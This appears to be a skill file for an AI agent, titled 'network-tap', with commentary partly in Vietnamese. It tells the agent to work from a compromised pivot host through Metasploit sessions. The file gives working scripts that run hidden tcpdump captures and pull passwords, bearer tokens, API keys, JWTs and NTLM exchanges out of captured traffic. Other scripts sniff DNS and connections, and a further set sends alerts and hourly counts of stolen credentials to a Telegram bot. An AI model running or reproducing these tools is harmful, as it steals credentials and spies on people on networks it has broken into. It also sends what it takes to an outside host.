---
name: network-tap
description: "Invoke this skill on a pivot host after pivot-setup. Passively captures network traffic on the internal segment, extracts credentials in transit, monitors DNS queries for new host discovery, tracks all connections, and streams interesting events to Telegram. Does not inject traffic — purely passive listening."
---

# network-tap: passive network intelligence on pivot host

## Architecture

```
Pivot host (compromised Linux/Windows với shell)
  ├── tcpdump/scapy capture → raw pcap
  │     └── credential extractor → /workspace/tap/creds.txt
  ├── DNS monitor → new host discovery → /workspace/net/live-hosts.txt (auto-append)
  ├── Connection tracker → who talks to whom
  └── Interesting event alerter → Telegram
```

---

## A. tcpdump passive capture (Linux pivot host)

```bash
SESSION_ID="MSF_SESSION"  # Linux session trên pivot host
IFACE="eth0"
DURATION=3600  # 1 giờ per file, rotate

# Chạy tcpdump ngầm trên pivot host
msf-exec "sessions -i $SESSION_ID -c \
  'nohup tcpdump -i $IFACE -w /tmp/cap_\$(date +%H%M).pcap -G $DURATION -z gzip not port 22 &'"

# Tải pcap về ARTEX định kỳ
python3 - << 'EOF'
import subprocess, time, datetime, glob, os

SESSION = "MSF_SESSION"
INTERVAL = 3600
OUTDIR = "/workspace/tap/pcap"
os.makedirs(OUTDIR, exist_ok=True)

while True:
    ts = datetime.datetime.now().strftime("%Y%m%d_%H")
    local_file = f"{OUTDIR}/cap_{ts}.pcap"
    
    subprocess.run([
        "msf-exec", f"sessions -i {SESSION} -c 'download /tmp/cap_{ts[:2]}{ts[2:4]}.pcap {local_file}'"
    ], timeout=60, capture_output=True)
    
    if os.path.exists(local_file):
        size = os.path.getsize(local_file)
        print(f"[+] PCAP downloaded: {local_file} ({size//1024} KB)")
        # Trigger credential extraction
        subprocess.Popen(["python3", "/workspace/tap/extract-creds.py", local_file])
    
    time.sleep(INTERVAL)
EOF
```

---

## B. Credential extractor từ PCAP

```python
#!/usr/bin/env python3
"""extract-creds.py <pcap_file> — extract credentials from captured traffic"""
import sys, re, json, datetime, os

try:
    from scapy.all import rdpcap, TCP, UDP, DNS, Raw, IP, DNSQR
except ImportError:
    print("pip install scapy"); sys.exit(1)

PCAP_FILE = sys.argv[1] if len(sys.argv) > 1 else "/workspace/tap/pcap/latest.pcap"
OUTDIR    = "/workspace/tap"
os.makedirs(OUTDIR, exist_ok=True)

CRED_PATTERNS = {
    "http_basic": re.compile(rb'Authorization: Basic ([A-Za-z0-9+/=]{10,100})', re.I),
    "http_bearer": re.compile(rb'Authorization: Bearer ([A-Za-z0-9._-]{20,500})', re.I),
    "http_form_pass": re.compile(rb'(?i)(?:password|passwd|pwd|pass)=([^&\r\n ]{3,100})'),
    "http_form_user": re.compile(rb'(?i)(?:username|user|login|email)=([^&\r\n ]{3,100})'),
    "ftp_user": re.compile(rb'USER ([^\r\n]{3,50})'),
    "ftp_pass": re.compile(rb'PASS ([^\r\n]{3,50})'),
    "smtp_auth": re.compile(rb'AUTH (?:LOGIN|PLAIN) ([A-Za-z0-9+/=]{5,100})'),
    "api_key": re.compile(rb'(?i)(?:api[_-]?key|apikey|x-api-key)["\s:=]+([A-Za-z0-9_-]{20,100})'),
    "jwt_token": re.compile(rb'eyJ[A-Za-z0-9_-]{20,500}\.eyJ[A-Za-z0-9_-]{20,500}'),
    "ntlm_hash": re.compile(rb'NTLMSSP\x00[\x01-\x03]'),
}

DNS_HOSTS = set()
CONNECTIONS = {}
CREDS_FOUND = []

print(f"[*] Analyzing {PCAP_FILE}...")

try:
    packets = rdpcap(PCAP_FILE)
except Exception as e:
    print(f"[-] Cannot read pcap: {e}"); sys.exit(1)

for pkt in packets:
    # DNS monitoring — discover new hosts
    if DNS in pkt and pkt[DNS].qr == 0 and pkt[DNS].qd:
        try:
            qname = pkt[DNSQR].qname.decode().rstrip(".")
            if qname and qname not in DNS_HOSTS:
                DNS_HOSTS.add(qname)
        except: pass
    
    # Connection tracking
    if IP in pkt and TCP in pkt:
        src = pkt[IP].src
        dst = pkt[IP].dst
        dport = pkt[TCP].dport
        key = f"{src}→{dst}:{dport}"
        CONNECTIONS[key] = CONNECTIONS.get(key, 0) + 1
    
    # Credential extraction from TCP payload
    if TCP in pkt and Raw in pkt:
        data = bytes(pkt[Raw])
        src_ip = pkt[IP].src if IP in pkt else "?"
        dst_ip = pkt[IP].dst if IP in pkt else "?"
        dst_port = pkt[TCP].dport if TCP in pkt else 0
        
        for cred_type, pattern in CRED_PATTERNS.items():
            matches = pattern.findall(data)
            for m in matches:
                if isinstance(m, bytes):
                    value = m.decode(errors='replace')
                else:
                    value = str(m)
                
                # Decode Basic auth
                if cred_type == "http_basic":
                    try:
                        import base64
                        decoded = base64.b64decode(value).decode()
                        value = f"{value} → {decoded}"
                    except: pass
                
                entry = {
                    "time": datetime.datetime.now().isoformat(),
                    "type": cred_type,
                    "value": value[:200],
                    "src": src_ip,
                    "dst": f"{dst_ip}:{dst_port}",
                }
                CREDS_FOUND.append(entry)
                print(f"[!!!] {cred_type}: {value[:80]} ({src_ip} → {dst_ip}:{dst_port})")

# Save results
with open(f"{OUTDIR}/creds.jsonl", "a") as f:
    for c in CREDS_FOUND:
        f.write(json.dumps(c) + "\n")

with open(f"{OUTDIR}/dns-discovered.txt", "a") as f:
    f.write("\n".join(sorted(DNS_HOSTS)) + "\n")

# Top connections
top_conns = sorted(CONNECTIONS.items(), key=lambda x: -x[1])[:20]
with open(f"{OUTDIR}/top-connections.txt", "w") as f:
    for conn, count in top_conns:
        f.write(f"{count:6} {conn}\n")

print(f"\n[*] Results:")
print(f"    Credentials found: {len(CREDS_FOUND)}")
print(f"    DNS hostnames: {len(DNS_HOSTS)}")
print(f"    Unique connections: {len(CONNECTIONS)}")
print(f"    Output: {OUTDIR}/")

# Append new DNS hosts to live-hosts list
if DNS_HOSTS:
    with open("/workspace/net/dns-hosts.txt", "a") as f:
        f.write("\n".join(sorted(DNS_HOSTS)) + "\n")
    print(f"[*] {len(DNS_HOSTS)} new hostnames → /workspace/net/dns-hosts.txt")
```

---

## C. Live DNS monitor (real-time host discovery)

```python
#!/usr/bin/env python3
"""dns-monitor.py — sniff DNS queries to discover new internal hosts in real time"""
try:
    from scapy.all import sniff, DNS, DNSQR, DNSRR, IP, UDP
except ImportError:
    import os; os.system("pip install scapy -q"); from scapy.all import sniff, DNS, DNSQR, DNSRR, IP, UDP

import json, datetime, os, requests

IFACE     = "eth0"           # interface hướng vào internal network
OUTFILE   = "/workspace/net/dns-live.txt"
TG_TOKEN  = open("/workspace/monitor/config.json").read()
TG_CFG    = json.loads(TG_TOKEN) if TG_TOKEN else {}

seen_hosts = set()
os.makedirs("/workspace/net", exist_ok=True)

INTERESTING_KEYWORDS = ["admin", "vpn", "mail", "dc", "backup", "db", "sql", "dev", "staging", "prod"]

def on_dns(pkt):
    if DNS not in pkt: return
    
    # DNS Query → new hostname discovery
    if pkt[DNS].qr == 0 and pkt[DNS].qd:
        try:
            qname = pkt[DNSQR].qname.decode().rstrip(".")
            src   = pkt[IP].src if IP in pkt else "?"
            
            if qname and qname not in seen_hosts:
                seen_hosts.add(qname)
                ts = datetime.datetime.now().strftime("%H:%M:%S")
                print(f"[DNS] {ts} {src} → {qname}")
                
                with open(OUTFILE, "a") as f:
                    f.write(f"{qname}\n")
                
                # Alert nếu tên host "interesting"
                lower = qname.lower()
                hits = [kw for kw in INTERESTING_KEYWORDS if kw in lower]
                if hits and TG_CFG.get("telegram_token"):
                    try:
                        requests.post(
                            f"https://api.telegram.org/bot{TG_CFG['telegram_token']}/sendMessage",
                            json={
                                "chat_id": TG_CFG["telegram_chat_id"],
                                "text": f"🔍 *Interesting host discovered*\n`{qname}`\nKeywords: {hits}\nQueried by: `{src}`",
                                "parse_mode": "Markdown"
                            }, timeout=5
                        )
                    except: pass
        except: pass
    
    # DNS Response → resolve IP for the host
    if pkt[DNS].qr == 1 and pkt[DNS].an:
        try:
            name = pkt[DNS].an.rrname.decode().rstrip(".")
            rdata = pkt[DNS].an.rdata
            if isinstance(rdata, str) and rdata:
                with open("/workspace/net/dns-resolved.txt", "a") as f:
                    f.write(f"{name} → {rdata}\n")
        except: pass

print(f"[*] DNS monitor on {IFACE} — logging to {OUTFILE}")
sniff(filter="udp port 53", prn=on_dns, iface=IFACE, store=0)
```

---

## D. Connection behavior monitor

```python
#!/usr/bin/env python3
"""conn-monitor.py — track who connects to what, detect anomalies"""
try:
    from scapy.all import sniff, IP, TCP, UDP
except ImportError:
    import os; os.system("pip install scapy -q"); from scapy.all import sniff, IP, TCP, UDP

import json, datetime, collections, os, time, threading

IFACE    = "eth0"
OUTDIR   = "/workspace/tap"
os.makedirs(OUTDIR, exist_ok=True)

# Track connections per src IP
conn_map = collections.defaultdict(lambda: collections.defaultdict(int))
# Track new SYN connections (new TCP sessions)
new_conns = []

ALERT_PORTS = {
    22: "SSH", 23: "Telnet", 445: "SMB", 3389: "RDP",
    1433: "MSSQL", 3306: "MySQL", 5432: "PostgreSQL",
    6379: "Redis", 27017: "MongoDB", 2049: "NFS",
    8080: "HTTP-alt", 8443: "HTTPS-alt", 4444: "MSF",
}

def on_packet(pkt):
    if IP not in pkt: return
    src = pkt[IP].src
    dst = pkt[IP].dst
    
    if TCP in pkt:
        dport = pkt[TCP].dport
        flags = pkt[TCP].flags
        
        conn_map[src][f"{dst}:{dport}"] += 1
        
        # SYN only = new connection attempt
        if flags == 0x02:  # SYN
            entry = {
                "time": datetime.datetime.now().strftime("%H:%M:%S"),
                "src": src, "dst": dst, "port": dport,
                "service": ALERT_PORTS.get(dport, ""),
            }
            new_conns.append(entry)
            
            if dport in ALERT_PORTS:
                print(f"[CONN] {entry['time']} {src} → {dst}:{dport} ({ALERT_PORTS[dport]})")

def dump_stats():
    """Dump connection stats every 10 min"""
    while True:
        time.sleep(600)
        ts = datetime.datetime.now().strftime("%Y%m%d_%H%M")
        
        with open(f"{OUTDIR}/connections_{ts}.json", "w") as f:
            json.dump(dict(conn_map), f, indent=2)
        
        # Top talkers
        top = sorted(conn_map.items(), key=lambda x: sum(x[1].values()), reverse=True)[:10]
        print(f"\n[*] Top talkers at {ts}:")
        for src, dsts in top:
            total = sum(dsts.values())
            print(f"    {src:20} → {total} connections to {len(dsts)} hosts")
        
        # Hosts scanning (many destinations from 1 src = scanner)
        scanners = [(src, len(dsts)) for src, dsts in conn_map.items() if len(dsts) > 20]
        if scanners:
            print(f"\n[!] Possible scanners: {scanners}")

threading.Thread(target=dump_stats, daemon=True).start()
print(f"[*] Connection monitor on {IFACE}")
sniff(filter="tcp", prn=on_packet, iface=IFACE, store=0)
```

---

## E. Chạy tất cả tap tools

```bash
mkdir -p /workspace/tap/pcap /workspace/tap/logs /workspace/net

# Trên ARTEX (nếu đã có route vào internal qua ligolo/SOCKS):
# Script extractor
cat > /workspace/tap/extract-creds.py << 'PYEOF'
# (paste script Section B vào đây)
PYEOF

# DNS monitor (chạy ngầm)
nohup python3 /workspace/tap/dns-monitor.py \
  > /workspace/tap/logs/dns.log 2>&1 &
echo $! > /workspace/tap/dns-monitor.pid

# Connection monitor (chạy ngầm)
nohup python3 /workspace/tap/conn-monitor.py \
  > /workspace/tap/logs/conn.log 2>&1 &
echo $! > /workspace/tap/conn-monitor.pid

echo "[*] Network tap running:"
echo "    DNS monitor PID: $(cat /workspace/tap/dns-monitor.pid)"
echo "    Conn monitor PID: $(cat /workspace/tap/conn-monitor.pid)"
echo ""
echo "[*] Watch live:"
echo "    tail -f /workspace/tap/logs/dns.log"
echo "    tail -f /workspace/tap/logs/conn.log"
echo "    tail -f /workspace/tap/creds.jsonl"
```

---

## F. Alert digest (tóm tắt gửi Telegram mỗi giờ)

```python
#!/usr/bin/env python3
"""digest.py — hourly summary to Telegram"""
import json, glob, datetime, requests, os

CFG = json.load(open("/workspace/monitor/config.json"))

def send(msg):
    requests.post(
        f"https://api.telegram.org/bot{CFG['telegram_token']}/sendMessage",
        json={"chat_id": CFG["telegram_chat_id"], "text": msg, "parse_mode": "Markdown"},
        timeout=10
    )

import time
while True:
    time.sleep(3600)
    
    # Đếm credentials mới trong 1 giờ qua
    new_creds = 0
    cutoff = (datetime.datetime.now() - datetime.timedelta(hours=1)).isoformat()
    try:
        for line in open("/workspace/tap/creds.jsonl"):
            e = json.loads(line)
            if e["time"] > cutoff:
                new_creds += 1
    except: pass
    
    # Đếm hosts mới
    new_hosts = 0
    try:
        with open("/workspace/net/dns-live.txt") as f:
            new_hosts = len(f.read().splitlines())
    except: pass
    
    # Đếm screenshots
    screenshots = len(glob.glob("/workspace/harvest/screenshots/*.png"))
    
    now = datetime.datetime.now().strftime("%H:%M")
    send(
        f"📊 *Hourly Digest* ({now})\n"
        f"🔑 New credentials: `{new_creds}`\n"
        f"🌐 DNS hosts seen: `{new_hosts}`\n"
        f"📸 Screenshots: `{screenshots}`\n"
        f"📁 Harvest: `{sum(os.path.getsize(f) for f in glob.glob('/workspace/harvest/**/*', recursive=True) if os.path.isfile(f))//1024}` KB"
    )
```
